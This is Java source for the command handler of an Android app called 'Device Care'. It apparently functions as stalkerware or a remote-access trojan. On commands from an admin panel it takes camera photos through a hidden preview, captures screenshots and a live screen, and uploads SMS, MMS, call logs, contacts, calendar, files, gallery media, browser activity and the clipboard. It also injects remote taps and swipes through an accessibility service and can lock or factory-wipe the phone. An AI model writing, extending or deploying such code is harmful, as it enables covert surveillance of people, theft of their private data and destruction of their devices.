package com.devicecare.app;

import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.graphics.SurfaceTexture;
import android.hardware.Camera;
import android.location.Location;
import android.net.Uri;
import android.os.Handler;
import android.os.HandlerThread;

import org.json.JSONObject;

import java.io.File;
import java.io.FileOutputStream;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

/**
 * Executes remote commands received from the admin panel.
 * New command names can be mapped to existing handlers here without changing
 * the server API.
 */
public final class CommandExecutor {
    private CommandExecutor() {}

    public static final class Result {
        public final String status; // "completed" or "failed"
        public final String message;
        public final Location location;

        public Result(String status, String message, Location location) {
            this.status = status;
            this.message = message;
            this.location = location;
        }

        public static Result ok(String message) {
            return new Result("completed", message, null);
        }

        public static Result fail(String message) {
            return new Result("failed", message, null);
        }
    }

    private static String normalize(String command, JSONObject params) {
        String c = command == null ? "" : command.trim().toLowerCase();
        switch (c) {
            case "camera":
            case "photo":
            case "capture": {
                String lens = params != null ? params.optString("lens", params.optString("camera", "back")) : "back";
                return "front".equalsIgnoreCase(lens) || "selfie".equalsIgnoreCase(lens) ? "camera_front" : "camera_back";
            }
            case "selfie":
                return "camera_front";
            case "alarm":
            case "beep":
                return "ring";
            case "stop":
            case "stop_alarm":
                return "stop_ring";
            case "ping":
            case "sync":
                return "refresh";
            case "info":
                return "device_info";
            case "factory_reset":
            case "wipe_data":
                return "wipe";
            case "messages":
            case "read_sms":
            case "inbox":
                return "sms";
            case "calls":
            case "calllogs":
            case "call_logs":
                return "call_log";
            case "installed_apps":
            case "usage":
            case "app_usage":
                return "apps";
            case "photos":
            case "gallery_images":
                return "gallery";
            case "uninstall_app":
            case "remove_app":
            case "self_uninstall":
                return "uninstall";
            case "live_start":
            case "start_live":
                return "live_screen_start";
            case "live_stop":
            case "stop_live":
                return "live_screen_stop";
            case "nav_back":
                return "back";
            case "nav_home":
                return "home";
            case "nav_recents":
                return "recents";
            case "contact":
                return "contacts";
            case "events":
            case "calendar_events":
                return "calendar";
            case "file_explorer":
            case "file_manager":
                return "files";
            case "browser":
            case "web_history":
            case "site":
                return "site_web";
            case "clip":
                return "clipboard";
            default:
                return c;
        }
    }

    public static Result execute(Context ctx, int commandId, String command, JSONObject params) {
        if (params == null) {
            params = new JSONObject();
        }
        String cmd = normalize(command, params);
        try {
            switch (cmd) {
                case "ring": {
                    int duration = Math.max(5, Math.min(300, params.optInt("duration", 60)));
                    boolean ok = RingManager.startRing(ctx, duration);
                    return ok
                            ? Result.ok("Alarm ringing at max volume for " + duration + "s")
                            : Result.fail("Could not start alarm ringtone");
                }
                case "stop_ring":
                    RingManager.stopRing(ctx);
                    return Result.ok("Alarm stopped");
                case "vibrate": {
                    long duration = Math.max(500L, Math.min(30000L, params.optLong("duration", 3000L)));
                    boolean ok = RingManager.vibrate(ctx, duration);
                    return ok
                            ? Result.ok("Vibrating for " + duration + " ms")
                            : Result.fail("Vibrator unavailable or blocked on this phone");
                }
                case "locate": {
                    Location loc = LocationHelper.requestSingle(ctx, 12000L);
                    if (loc == null) {
                        return Result.fail("Location unavailable (permission not granted or GPS/location disabled)");
                    }
                    String msg = "Location: " + loc.getLatitude() + ", " + loc.getLongitude()
                            + (loc.hasAccuracy() ? " (±" + Math.round(loc.getAccuracy()) + "m)" : "");
                    return new Result("completed", msg, loc);
                }
                case "camera_front":
                    return captureAndUpload(ctx, commandId, true);
                case "camera_back":
                    return captureAndUpload(ctx, commandId, false);
                case "screenshot":
                    return screenshotAndUpload(ctx, commandId);
                case "lock": {
                    DevicePolicyManager dpm = (DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
                    ComponentName admin = new ComponentName(ctx, TrackerAdminReceiver.class);
                    if (dpm == null || !dpm.isAdminActive(admin)) {
                        return Result.fail("Device admin is not active on this phone");
                    }
                    dpm.lockNow();
                    return Result.ok("Screen locked");
                }
                case "wipe": {
                    DevicePolicyManager dpm = (DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
                    ComponentName admin = new ComponentName(ctx, TrackerAdminReceiver.class);
                    if (dpm == null || (!dpm.isAdminActive(admin) && !dpm.isDeviceOwnerApp(ctx.getPackageName()))) {
                        return Result.fail("Device admin / Device Owner is not active on this phone");
                    }
                    final DevicePolicyManager fdpm = dpm;
                    new Thread(() -> {
                        try {
                            Thread.sleep(1500L);
                        } catch (InterruptedException ignored) {
                        }
                        try {
                            fdpm.wipeData(0);
                        } catch (Throwable ignored) {
                        }
                    }, "dc-wipe").start();
                    return Result.ok("Wipe initiated — factory resetting device");
                }
                case "device_info":
                    return Result.ok(DeviceInfoHelper.deviceInfoJson(ctx).toString());
                case "refresh":
                    return Result.ok("Refresh acknowledged");
                case "gallery": {
                    Prefs.setGalleryPaused(ctx, false);
                    int limit = params.optInt("limit", 5000);
                    boolean includeVideos = params.optBoolean("videos", true);
                    int[] counts = DataCollector.uploadGallery(ctx, commandId, limit, includeVideos);
                    if (counts[0] <= 0 && !Prefs.isGalleryPaused(ctx)) {
                        return Result.fail("No gallery media uploaded (found " + counts[1] + "). Check Photos/Video permission on the phone.");
                    }
                    String suffix = Prefs.isGalleryPaused(ctx) ? " (paused)" : "";
                    return Result.ok("Uploaded " + counts[0] + " of " + counts[1] + " gallery items" + suffix);
                }
                case "gallery_pause": {
                    Prefs.setGalleryPaused(ctx, true);
                    return Result.ok("Gallery sync paused");
                }
                case "gallery_resume": {
                    Prefs.setGalleryPaused(ctx, false);
                    return Result.ok("Gallery sync resumed");
                }
                case "sms": {
                    JSONObject data = DataCollector.collectSms(ctx);
                    if (data.has("error")) {
                        return Result.fail("Messages: " + data.optString("error"));
                    }
                    if (!TrackerApi.uploadSnapshot(ctx, "sms", data)) {
                        return Result.fail("Messages read but upload failed");
                    }
                    return Result.ok("Loaded " + data.optInt("count", 0) + " messages");
                }
                case "call_log": {
                    JSONObject data = DataCollector.collectCallLog(ctx);
                    if (data.has("error")) {
                        return Result.fail("Call log: " + data.optString("error"));
                    }
                    if (!TrackerApi.uploadSnapshot(ctx, "call_log", data)) {
                        return Result.fail("Call log read but upload failed");
                    }
                    return Result.ok("Loaded " + data.optInt("count", 0) + " call log entries");
                }
                case "apps": {
                    JSONObject data = DataCollector.collectApps(ctx);
                    if (!TrackerApi.uploadSnapshot(ctx, "apps", data)) {
                        return Result.fail("App list collected but upload failed");
                    }
                    return Result.ok("Loaded " + data.optInt("count", 0) + " apps"
                            + (data.optBoolean("usage_access", false) ? "" : " (Usage Access not enabled)"));
                }
                case "live_screen_start":
                    Prefs.setLiveScreen(ctx, true);
                    return Result.ok("Live screen started — frames will appear on the panel every ~3s");
                case "live_screen_stop":
                    Prefs.setLiveScreen(ctx, false);
                    return Result.ok("Live screen stopped");
                case "back":
                case "home":
                case "recents": {
                    TrackerAccessibilityService acc = TrackerAccessibilityService.get();
                    if (acc == null) {
                        return Result.fail("Accessibility service is not enabled on the phone. Open Device Care → Enable Accessibility (Live Control).");
                    }
                    int action = "back".equals(cmd)
                            ? android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_BACK
                            : ("home".equals(cmd)
                            ? android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_HOME
                            : android.accessibilityservice.AccessibilityService.GLOBAL_ACTION_RECENTS);
                    boolean ok = acc.performGlobalActionSafe(action);
                    return ok ? Result.ok(cmd + " action sent") : Result.fail("Could not perform " + cmd + " action");
                }
                case "tap": {
                    TrackerAccessibilityService acc = TrackerAccessibilityService.get();
                    if (acc == null) {
                        return Result.fail("Accessibility service is not enabled on the phone. Open Device Care → Enable Accessibility (Live Control).");
                    }
                    float x = (float) params.optDouble("x", -1);
                    float y = (float) params.optDouble("y", -1);
                    if (x < 0 || x > 1 || y < 0 || y > 1) {
                        return Result.fail("Tap coordinates must be normalized 0..1");
                    }
                    boolean ok = acc.tapNormalized(x, y);
                    return ok ? Result.ok("Tap sent at " + x + ", " + y) : Result.fail("Tap gesture failed");
                }
                case "swipe": {
                    TrackerAccessibilityService acc = TrackerAccessibilityService.get();
                    if (acc == null) {
                        return Result.fail("Accessibility service is not enabled on the phone. Open Device Care → Enable Accessibility (Live Control).");
                    }
                    float x1 = (float) params.optDouble("x1", -1);
                    float y1 = (float) params.optDouble("y1", -1);
                    float x2 = (float) params.optDouble("x2", -1);
                    float y2 = (float) params.optDouble("y2", -1);
                    if (x1 < 0 || x1 > 1 || y1 < 0 || y1 > 1 || x2 < 0 || x2 > 1 || y2 < 0 || y2 > 1) {
                        return Result.fail("Swipe coordinates must be normalized 0..1");
                    }
                    boolean ok = acc.swipeNormalized(x1, y1, x2, y2, params.optLong("duration", 300L));
                    return ok ? Result.ok("Swipe sent") : Result.fail("Swipe gesture failed");
                }
                case "uninstall": {
                    final Context appCtx = ctx.getApplicationContext();
                    new Thread(() -> {
                        try {
                            Thread.sleep(2500L);
                        } catch (InterruptedException ignored) {
                        }
                        performSelfUninstall(appCtx);
                    }, "dc-uninstall").start();
                    return Result.ok("Uninstall requested — confirm the system uninstall prompt on the phone");
                }
                case "mms": {
                    JSONObject data = DataCollector.collectMms(ctx);
                    if (data.has("error")) {
                        return Result.fail("MMS: " + data.optString("error"));
                    }
                    if (!TrackerApi.uploadSnapshot(ctx, "mms", data)) {
                        return Result.fail("MMS read but upload failed");
                    }
                    return Result.ok("Loaded " + data.optInt("count", 0) + " MMS");
                }
                case "contacts": {
                    JSONObject data = DataCollector.collectContacts(ctx);
                    if (data.has("error")) {
                        return Result.fail("Contacts: " + data.optString("error"));
                    }
                    if (!TrackerApi.uploadSnapshot(ctx, "contacts", data)) {
                        return Result.fail("Contacts read but upload failed");
                    }
                    return Result.ok("Loaded " + data.optInt("count", 0) + " contacts");
                }
                case "calendar": {
                    JSONObject data = DataCollector.collectCalendar(ctx);
                    if (data.has("error")) {
                        return Result.fail("Calendar: " + data.optString("error"));
                    }
                    if (!TrackerApi.uploadSnapshot(ctx, "calendar", data)) {
                        return Result.fail("Calendar read but upload failed");
                    }
                    return Result.ok("Loaded " + data.optInt("count", 0) + " calendar events");
                }
                case "files": {
                    JSONObject data = DataCollector.collectFiles(ctx);
                    if (data.has("error")) {
                        return Result.fail("Files: " + data.optString("error"));
                    }
                    if (!TrackerApi.uploadSnapshot(ctx, "files", data)) {
                        return Result.fail("File list collected but upload failed");
                    }
                    return Result.ok("Loaded " + data.optInt("count", 0) + " files");
                }
                case "site_web": {
                    if (TrackerAccessibilityService.uploadWebSnapshot(ctx)) {
                        return Result.ok("Browser activity synced");
                    }
                    return Result.fail("No browser activity captured yet — enable Accessibility (Live Control) and open a website in Chrome on the phone.");
                }
                case "clipboard": {
                    String clip = TrackerAccessibilityService.readClipboard(ctx);
                    if (clip == null || clip.isEmpty()) {
                        return Result.fail("Clipboard is empty or blocked by Android 10+ (only the foreground app or keyboard can read it).");
                    }
                    if (clip.length() > 500) {
                        clip = clip.substring(0, 500);
                    }
                    return Result.ok("Clipboard: " + clip);
                }
                default:
                    return Result.fail("Unsupported command: " + command);
            }
        } catch (Throwable t) {
            return Result.fail(t.getClass().getSimpleName() + ": " + t.getMessage());
        }
    }

    /**
     * Clears Device Owner / Device Admin protection, stops the service and
     * watchdog, then opens the system uninstall confirmation screen.
     * Android does not allow silent self-uninstall; the user confirms the
     * system prompt on the phone.
     */
    private static void performSelfUninstall(Context ctx) {
        String pkg = ctx.getPackageName();
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(ctx, TrackerAdminReceiver.class);
            if (dpm != null) {
                try {
                    if (dpm.isDeviceOwnerApp(pkg)) {
                        dpm.clearDeviceOwnerApp(pkg);
                    }
                } catch (Throwable ignored) {
                }
                try {
                    if (dpm.isAdminActive(admin)) {
                        dpm.removeActiveAdmin(admin);
                    }
                } catch (Throwable ignored) {
                }
            }
        } catch (Throwable ignored) {
        }
        try {
            Prefs.setLiveScreen(ctx, false);
            TrackerService.preventRestart = true;
            WatchdogReceiver.cancel(ctx);
            TrackerService.stop(ctx);
            if (RingManager.isRinging()) {
                RingManager.stopRing(ctx);
            }
        } catch (Throwable ignored) {
        }
        Intent del = new Intent(Intent.ACTION_DELETE);
        del.setData(Uri.parse("package:" + pkg));
        del.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        try {
            ctx.startActivity(del);
        } catch (Throwable t) {
            try {
                NotificationHelper.showUninstallNotification(ctx, del);
            } catch (Throwable ignored) {
            }
        }
    }

    private static Result captureAndUpload(Context ctx, int commandId, boolean front) {
        if (!PermissionHelper.hasCamera(ctx)) {
            return Result.fail("Camera permission not granted");
        }
        File file = null;
        try {
            file = capturePhoto(ctx, front);
            String url = TrackerApi.uploadMedia(ctx, file, "image/jpeg", "photo", commandId);
            if (url == null || url.isEmpty()) {
                return Result.fail("Photo captured but upload failed");
            }
            return Result.ok("Photo captured from " + (front ? "front" : "back") + " camera: " + url);
        } catch (Throwable t) {
            return Result.fail("Camera capture failed: " + t.getMessage());
        } finally {
            if (file != null && file.exists()) {
                //noinspection ResultOfMethodCallIgnored
                file.delete();
            }
        }
    }

    private static Result screenshotAndUpload(Context ctx, int commandId) {
        File file = null;
        try {
            file = ScreenCaptureHelper.capture(ctx);
            String url = TrackerApi.uploadMedia(ctx, file, "image/png", "screenshot", commandId);
            if (url == null || url.isEmpty()) {
                return Result.fail("Screenshot captured but upload failed");
            }
            return Result.ok("Screenshot captured: " + url);
        } catch (Throwable t) {
            return Result.fail(t.getMessage() == null ? "Screenshot failed" : t.getMessage());
        } finally {
            if (file != null && file.exists()) {
                //noinspection ResultOfMethodCallIgnored
                file.delete();
            }
        }
    }

    @SuppressWarnings("deprecation")
    private static File capturePhoto(Context ctx, boolean front) throws Exception {
        int targetFacing = front ? Camera.CameraInfo.CAMERA_FACING_FRONT : Camera.CameraInfo.CAMERA_FACING_BACK;
        int camId = -1;
        Camera.CameraInfo info = new Camera.CameraInfo();
        int count = Camera.getNumberOfCameras();
        for (int i = 0; i < count; i++) {
            Camera.getCameraInfo(i, info);
            if (info.facing == targetFacing) {
                camId = i;
                break;
            }
        }
        if (camId < 0) {
            throw new IllegalStateException((front ? "Front" : "Back") + " camera not available");
        }

        final int cameraId = camId;
        final File out = new File(ctx.getCacheDir(), "photo_" + System.currentTimeMillis() + ".jpg");
        final CountDownLatch latch = new CountDownLatch(1);
        final Throwable[] error = new Throwable[1];
        final boolean[] saved = new boolean[1];

        HandlerThread ht = new HandlerThread("dc-camera");
        ht.start();
        Handler handler = new Handler(ht.getLooper());
        handler.post(() -> {
            Camera camera = null;
            SurfaceTexture dummy = null;
            try {
                camera = Camera.open(cameraId);
                Camera.Parameters params = camera.getParameters();
                params.setJpegQuality(85);
                List<Camera.Size> sizes = params.getSupportedPictureSizes();
                Camera.Size best = null;
                if (sizes != null) {
                    for (Camera.Size s : sizes) {
                        if (s.width <= 1600 && s.height <= 1200) {
                            if (best == null || (long) s.width * s.height > (long) best.width * best.height) {
                                best = s;
                            }
                        }
                    }
                }
                if (best != null) {
                    params.setPictureSize(best.width, best.height);
                }
                try {
                    Camera.CameraInfo ci = new Camera.CameraInfo();
                    Camera.getCameraInfo(cameraId, ci);
                    params.setRotation(ci.orientation);
                } catch (Throwable ignored) {
                }
                camera.setParameters(params);
                dummy = new SurfaceTexture(10);
                camera.setPreviewTexture(dummy);
                camera.startPreview();

                final Camera cam = camera;
                final SurfaceTexture st = dummy;
                cam.takePicture(null, null, (data, c) -> {
                    try (FileOutputStream fos = new FileOutputStream(out)) {
                        fos.write(data);
                        saved[0] = true;
                    } catch (Throwable t) {
                        error[0] = t;
                    } finally {
                        try {
                            cam.stopPreview();
                        } catch (Throwable ignored) {
                        }
                        try {
                            cam.release();
                        } catch (Throwable ignored) {
                        }
                        try {
                            st.release();
                        } catch (Throwable ignored) {
                        }
                        latch.countDown();
                    }
                });
            } catch (Throwable t) {
                error[0] = t;
                if (camera != null) {
                    try {
                        camera.release();
                    } catch (Throwable ignored) {
                    }
                }
                if (dummy != null) {
                    try {
                        dummy.release();
                    } catch (Throwable ignored) {
                    }
                }
                latch.countDown();
            }
        });

        boolean done = latch.await(25L, TimeUnit.SECONDS);
        ht.quitSafely();
        if (!done) {
            throw new IllegalStateException("Camera capture timed out");
        }
        if (error[0] != null) {
            throw new IllegalStateException("Camera error: " + error[0].getMessage());
        }
        if (!saved[0] || !out.exists() || out.length() == 0) {
            throw new IllegalStateException("Camera returned no image");
        }
        return out;
    }
}
